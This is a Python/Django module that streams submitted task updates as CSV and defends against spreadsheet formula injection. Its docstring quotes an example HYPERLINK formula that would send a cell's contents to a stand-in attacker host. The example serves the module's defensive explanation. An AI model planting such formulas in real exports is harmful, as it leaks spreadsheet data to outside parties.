"""CSV export of submitted updates (policy.can_export_updates).

What is exported is exactly what the exporter could open: `TaskUpdate.visible_to`,
never a draft. Each export is audited — it is the one way a large slice of the
record leaves the app.

**Formula injection.** A spreadsheet treats a cell that starts with `=`, `+`,
`-`, `@`, tab or carriage return as a formula, so an update body such as
`=HYPERLINK("https://evil.example?"&A1, "click")` would run when a manager opens
the file. Every text cell that starts with one of those is prefixed with `'`,
which spreadsheets display as plain text (OWASP "CSV Injection").

Streamed row by row, so a year of updates doesn't sit in memory.
"""

import csv
from datetime import timedelta

from django.utils.timezone import localtime, now

from apps.core.markdown import plain_text
from apps.tasks.models import TaskUpdate, UpdateStatus

#: Periods offered, in days.
PERIODS = (7, 30, 90, 365)
DEFAULT_PERIOD = 30

HEADER = [
    "Submitted",
    "Work date",
    "Project code",
    "Project",
    "Task",
    "Author",
    "Author email",
    "Status",
    "Progress %",
    "Hours",
    "Went backwards",
    "Why it went backwards",
    "What was done",
    "In the way",
    "Reviewed by",
    "Reviewed at",
    "Review comment",
]

FORMULA_START = ("=", "+", "-", "@", "\t", "\r")


def safe_cell(value):
    """A value as it should appear in the CSV: text that could be read as a
    formula is defused; numbers and empty cells pass through untouched."""
    if value is None:
        return ""
    if isinstance(value, (int, float)) or not isinstance(value, str):
        return value
    if value.startswith(FORMULA_START):
        return "'" + value
    return value


def updates_for_export(viewer, days):
    return (
        TaskUpdate.objects.filter(
            pk__in=TaskUpdate.objects.visible_to(viewer)
            .exclude(status=UpdateStatus.DRAFT)
            .values("pk"),
            submitted_at__gte=now() - timedelta(days=days),
        )
        .select_related("task__project", "author", "review__reviewer")
        .order_by("submitted_at", "pk")
    )


def _stamp(value):
    return localtime(value).strftime("%Y-%m-%d %H:%M") if value else ""


def row_for(update):
    review = update.review_or_none
    return [
        _stamp(update.submitted_at),
        update.work_date.isoformat() if update.work_date else "",
        update.task.project.code,
        update.task.project.name,
        update.task.title,
        update.author.full_name,
        update.author.email,
        update.get_status_display(),
        update.progress_percent,
        str(update.hours_spent),
        "yes" if update.is_regression else "",
        update.regression_reason,
        # The words as a reader saw them, not Markdown syntax.
        plain_text(update.body_md),
        plain_text(update.blockers_md),
        review.reviewer.full_name if review else "",
        _stamp(review.reviewed_at) if review else "",
        plain_text(review.comment_md) if review else "",
    ]


class _Echo:
    """csv.writer wants a file; this hands each written line straight back."""

    def write(self, value):
        return value


def csv_lines(updates):
    writer = csv.writer(_Echo())
    # A byte-order mark so Excel opens the file as UTF-8 (names with accents, em dashes).
    yield "﻿" + writer.writerow(HEADER)
    for update in updates.iterator(chunk_size=500):
        yield writer.writerow([safe_cell(v) for v in row_for(update)])
